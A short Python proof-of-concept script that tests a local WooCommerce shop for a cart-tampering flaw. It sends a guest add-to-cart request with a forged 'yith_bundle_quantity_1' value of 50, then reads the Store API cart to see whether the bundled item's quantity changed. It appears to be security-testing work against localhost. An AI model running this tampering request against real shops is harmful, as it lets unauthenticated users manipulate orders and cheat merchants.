import requests, json
BASE="http://localhost:8080"
s=requests.Session()
s.headers.update({"User-Agent":"rt-guest"})
# establish WC session
s.get(BASE+"/?p=275")
# guest add-to-cart WITH tamper param (no auth, no nonce - classic WC add-to-cart)
r=s.post(BASE+"/", params={"add-to-cart":"275"}, data={"quantity":"1","yith_bundle_quantity_1":"50"}, allow_redirects=True)
print("add-to-cart status:", r.status_code)
cookies=[c.name for c in s.cookies]
print("has WC session cookie:", any("woocommerce_session" in c for c in cookies))
# read cart via Store API with same session
r2=s.get(BASE+"/wp-json/wc/store/v1/cart")
try:
    cart=r2.json()
    items=[(i.get("name"), i.get("quantity")) for i in cart.get("items",[])]
    print("store cart items:", items)
    print("cart total:", cart.get("totals",{}).get("total_price"), "(minor units)")
    widget=[i for i in cart.get("items",[]) if i.get("id")==274]
    if widget:
        print("=== Widget qty in guest HTTP cart:", widget[0]["quantity"], "(1=safe, 50=tampered) ===")
except Exception as e:
    print("store api not json:", r2.status_code, r2.text[:200])
